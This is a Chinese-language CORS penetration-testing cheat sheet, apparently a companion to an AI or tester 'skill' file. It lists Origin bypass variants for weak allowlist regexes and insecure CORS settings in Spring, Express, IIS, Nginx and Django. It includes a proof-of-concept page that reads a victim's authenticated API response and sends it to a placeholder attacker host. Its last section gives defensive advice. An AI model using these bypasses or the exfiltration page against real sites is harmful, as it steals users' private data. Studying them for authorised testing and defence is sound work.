# CORS 绕过 case 与框架默认

本文件是 [cors SKILL.md](../SKILL.md) 的正则绕过变体与各框架默认 CORS 配速查。

## 1. 正则白名单弱匹配 case

逐个发 `Origin:` 头，看 ACAO 是否反射：

```
https://target.com.evil.com
https://evil.com/target.com
https://evil.com#target.com
https://target.com.evil
https://target.com.evil.com.evil.com
https://target.com\x60.evil.com
https://target.com%2e.evil.com
https://TARGET.com.evil.com              # 大小写
https://target.com:80.evil.com
https://target.com@evil.com
https://eviltarget.com                   # 子串匹配
https://target.com.evil                  # 后缀
```

判定：ACAO 反射我构造的 Origin → 白名单正则匹配到该变体 → 漏洞。

## 2. 常见弱正则

| 正则 / 判断 | 绕过 |
|---|---|
| `.*target\.com.*` | 任何含 target.com 的 origin |
| `target\.com$`（缺 `^`） | `evil.com#target.com` |
| `^https?://.*\.target\.com` | `https://target.com.evil.com`（如正则措辞不严） |
| `endsWith('target.com')` | `eviltarget.com` |
| `includes('target.com')` | `evil.com#target.com` |
| `^https://[^/]+\.target\.com/` | 子域借用 |

## 3. 各框架默认 CORS 配

### Spring `@CrossOrigin` / CorsConfiguration
```java
@CrossOrigin(origins = "*")          // 通配，但允许 credentials 时禁用 *
@CrossOrigin(origins = "https://*.target.com")  // 不支持通配，需显式列
```
- 误用 `allowedOrigins("*")` + `allowCredentials(true)` → Spring 在 5.3+ 拒绝，但老版可能反射。
- 用 `addAllowedOriginPattern("https://*.target.com")` 才生效通配，但**默认不校子域借用**风险。

### Express `cors` 中间件
```js
app.use(cors({origin: true, credentials: true}))  // 反射 Origin + 凭据 = 严重
app.use(cors({origin: '*', credentials: true}))    // 浏览器禁，无效
app.use(cors({origin: (o,cb)=>cb(null,o)}))        // 手写反射 = 严重
app.use(cors({origin: /target\.com$/}))            // 弱正则
```

### ASP.NET / IIS CORS
```xml
<add origin="*" allowCredentials="true" />   <!-- IIS 拒绝 * + 凭据 -->
<add origin="https://*.target.com" />         <!-- 支持 *，子域借用风险 -->
```

### Nginx 手写 add_header
```nginx
add_header Access-Control-Allow-Origin $http_origin always;  # 反射 Origin = 严重
add_header Access-Control-Allow-Credentials true always;
```
最常见手误：反射 `$http_origin` 无白名单校验。

### Django `django-cors-headers`
```python
CORS_ALLOW_ALL_ORIGINS = True                 # 等同 *
CORS_ALLOWED_ORIGINS = [...]                   # 精确
CORS_ALLOWED_ORIGIN_REGEXES = [r'^https://.*\.target\.com$']  # 正则，易写弱
```

## 4. null origin 各来源

| 来源 | Origin 值 |
|---|---|
| sandbox iframe（无 allow-same-origin） | null |
| `data:text/html,...` 页 | null |
| `file://` 页 | null |
| 跨协议跳转（HTTP→file） | null |
| 重定向链 IE/老 Edge | null |

服务器若 `if (origin == 'null') setACAO('null')` → 任意 sandbox iframe 可跨域带 Cookie 读。

## 5. AC-Allow-Headers/Methods 反射

```http
Access-Control-Allow-Headers: Authorization, Content-Type, *
Access-Control-Allow-Methods: *
```
部分实现反射请求的 `Access-Control-Request-Headers` → 配合 ACAC:true 可跨域带任意 header（含 Authorization）。

## 6. PoC HTML 模板（反射+凭据）

```html
<!doctype html><html><body>
<script>
fetch('https://TARGET/api/me', {credentials:'include'})
  .then(r=>r.text())
  .then(d=>{
    document.body.innerText = d;
    // OOB 外带到攻击者
    fetch('https://ATTACKER/?leak='+encodeURIComponent(d));
  });
</script>
</body></html>
```

## 7. 检测工具

- **CORScanner** / **corsy**：批量扫 ACAO 反射/null/正则
- **Burp Scanner**：被动扫 CORS 配置
- 手测：curl + 多 Origin 头变体最快

## 8. 防御方向（反向理解漏洞）

- 永不 `ACAO:*` + `ACAC:true`（浏览器虽禁，配置侧也别写）
- 白名单精确匹配，不用正则匹配子域（用 `allowedOrigins` 列表）
- 不反射 Origin 头；不从 Origin 派生 ACAO 而无白名单校验
- 不接受 null origin
